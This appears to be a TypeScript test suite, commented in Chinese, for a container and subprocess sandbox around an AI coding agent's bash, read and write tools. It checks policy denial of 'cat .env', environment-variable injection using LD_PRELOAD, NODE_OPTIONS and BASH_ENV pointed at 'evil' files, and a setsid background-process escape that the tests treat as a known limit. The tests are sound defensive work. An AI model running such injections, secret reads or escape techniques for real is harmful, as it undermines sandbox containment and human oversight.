  assert.throws(() => computeContainerMounts({ ...ctx, readRoots: [], writeRoots: [homedir()] }), /HOME/);
  assert.throws(() => computeContainerMounts({ ...ctx, readRoots: [], writeRoots: ["/home"] }), /too broad/);
  // 相对路径的 policy root 以 binding.cwd 为基准解析后可用
  const rel = mk("relbase");
  mkdirSync(join(rel, "inner"));
  const policy = makePolicy(["inner"], ["inner"]);
  const relCtx = createToolSandboxContext({ mode: "container", binding: makeBinding(rel, policy), image: IMAGE });
  assert.deepEqual(relCtx.writeRoots, [join(rel, "inner")]);
});

// ---------------------------------------------------------------------------
// 缺 docker / 缺镜像 / 镜像没 bash
// ---------------------------------------------------------------------------

live("assertToolSandboxReady：缺镜像、镜像无 bash、docker 不可用都 fail-closed 且信息清楚", async () => {
  await assert.rejects(assertToolSandboxReady("container", { image: "dw-no-such-image:0" }), /not present locally/);

  // 无 bash 的镜像：docker import 一个只含一个普通文件的 tar。
  const dir = tmpDir("live-nobash-");
  writeFileSync(join(dir, "x"), "x");
  const tar = join(dir, "img.tar");
  execFileSync("tar", ["-cf", tar, "-C", dir, "x"]);
  execFileSync("sh", ["-c", `docker import ${tar} dw-live-nobash:test`]);
  cleanups.push(() => spawnSync("docker", ["rmi", "-f", "dw-live-nobash:test"], { stdio: "ignore" }));
  await assert.rejects(assertToolSandboxReady("container", { image: "dw-live-nobash:test" }), /cannot run `bash -c true`/);

  // 正常镜像通过
  await assertToolSandboxReady("container", { image: IMAGE });

  // 没有 docker 二进制
  const savedPath = process.env.PATH;
  const emptyBin = tmpDir("live-nopath-");
  process.env.PATH = emptyBin;
  try {
    await assert.rejects(assertToolSandboxReady("container", { image: IMAGE }), /docker unavailable/);
  } finally {
    process.env.PATH = savedPath;
  }
  // daemon 不可达
  const savedHost = process.env.DOCKER_HOST;
  process.env.DOCKER_HOST = "unix:///nonexistent/docker.sock";
  try {
    await assert.rejects(assertToolSandboxReady("container", { image: IMAGE }), /docker unavailable/);
  } finally {
    if (savedHost === undefined) delete process.env.DOCKER_HOST;
    else process.env.DOCKER_HOST = savedHost;
  }
});

// ---------------------------------------------------------------------------
// 与 Path B + 真 SDK 工具组合
// ---------------------------------------------------------------------------

live("真 SDK bash 工具 + Path B + 容器：被拒命令不起容器；放行命令在容器里跑", async () => {
  const sdk = await import("@earendil-works/pi-coding-agent");
  const root = tmpDir("live-sdk-");
  writeFileSync(join(root, ".env"), "TOKEN=abc");
  const policy = makePolicy([root], [root], { tools: { allow: [], deny: [] } });
  const binding = makeBinding(root, policy);
  const ctx = createToolSandboxContext({ mode: "container", binding, image: IMAGE });
  const coding = sdk.createCodingTools(root, buildSandboxCodingToolOptions(ctx)) as unknown as ToolDefinition[];
  const byName = (n: string) => coding.find((t) => t.name === n)!;
  const bash = byName("bash");
  const read = byName("read");
  const write = byName("write");
  const wrappedBash = wrapToolWithTaskPolicy(bash!, { pinnedBinding: binding, toolName: "bash" });
  const events: PolicyDeniedEvent[] = [];
  const off = onPolicyDenied((e) => events.push(e));
  try {
    const denied = (await wrappedBash.execute("1", { command: "cat .env" }, undefined, undefined, undefined as never)) as { isError?: boolean };
    assert.equal(denied.isError, true);
    assert.equal(dwContainers().length, 0);
    const ok = (await wrappedBash.execute("2", { command: "echo from-container; id -u" }, undefined, undefined, undefined as never)) as {
      content: Array<{ text: string }>;
      isError?: boolean;
    };
    assert.notEqual(ok.isError, true);
    assert.match(ok.content[0]!.text, /from-container/);
    assert.match(ok.content[0]!.text, new RegExp(String(process.getuid!())));
    // fs 工具：同一沙箱里读写在宿主进程内受 realpath 约束
    const w = wrapToolWithTaskPolicy(write!, { pinnedBinding: binding, toolName: "write" });
    await w.execute("3", { path: join(root, "w.txt"), content: "hi" }, undefined, undefined, undefined as never);
    assert.equal(readFileSync(join(root, "w.txt"), "utf8"), "hi");
    const r = (await wrapToolWithTaskPolicy(read!, { pinnedBinding: binding, toolName: "read" }).execute(
      "4",
      { path: join(root, ".env") },
      undefined,
      undefined,
      undefined as never,
    )) as { isError?: boolean };
    assert.equal(r.isError, true);
  } finally {
    off?.();
  }
});

live("默认 wall timeout：未给 timeout 的命令也不会无限挂", async () => {
  const root = tmpDir("live-defto-");
  const ctx = containerCtx(root, { defaultTimeoutSec: 2 });
  const r = await run(ctx, "sleep 303");
  assert.match(String(r.error?.message), /timeout:2/);
  assert.deepEqual(dwContainers(), []);
});

void chmodSync;

// ---------------------------------------------------------------------------
// subprocess 模式的对照项（不需要 docker，始终运行）
// ---------------------------------------------------------------------------

test("subprocess 模式：BASH_ENV / ENV / LD_PRELOAD / NODE_OPTIONS 不继承；双 fork 脱离的后台进程存活（已文档化的上限）", async () => {
  const root = tmpDir("live-sub-");
  const evil = join(root, "evil.sh");
  writeFileSync(evil, "echo BASH_ENV_RAN");
  const saved: Record<string, string | undefined> = {};
  const inject: Record<string, string> = {
    BASH_ENV: evil,
    ENV: evil,
    LD_PRELOAD: "/tmp/evil.so",
    NODE_OPTIONS: "--require /tmp/evil.js",
    PROMPT_COMMAND: "echo PROMPT_RAN",
    DW_LIVE_SECRET: "s3cr3t",
  };
  for (const [k, v] of Object.entries(inject)) {
    saved[k] = process.env[k];
    process.env[k] = v;
  }
  const policy = makePolicy([root], [root]);
  const ctx = createToolSandboxContext({ mode: "subprocess", binding: makeBinding(root, policy) });
  try {
    const r = await run(ctx, "env; echo ---; (setsid sleep 40421 &) ; ( ( sleep 40422 & ) & ); echo started", { timeout: 20 });
    assert.equal(r.exitCode, 0, r.out);
    for (const k of Object.keys(inject)) assert.ok(!r.out.includes(`${k}=`), `${k} leaked`);
    assert.doesNotMatch(r.out, /BASH_ENV_RAN|PROMPT_RAN/);
    // setsid 脱离进程组：存活（KNOWN-LIMIT）；`( ( cmd & ) & )` 仍在同一进程组，被清扫。
    await new Promise((r2) => setTimeout(r2, 400));
    assert.equal(hostHasProcess("sleep 40421"), true, "setsid 逃逸进程应存活（文档化上限）");
    assert.equal(hostHasProcess("sleep 40422"), false, "同进程组的双 fork 应被清扫");
  } finally {
    spawnSync("pkill", ["-f", "sleep 40421"]);
    spawnSync("pkill", ["-f", "sleep 40422"]);
    for (const [k, v] of Object.entries(saved)) {
      if (v === undefined) delete process.env[k];
      else process.env[k] = v;
    }
  }
});
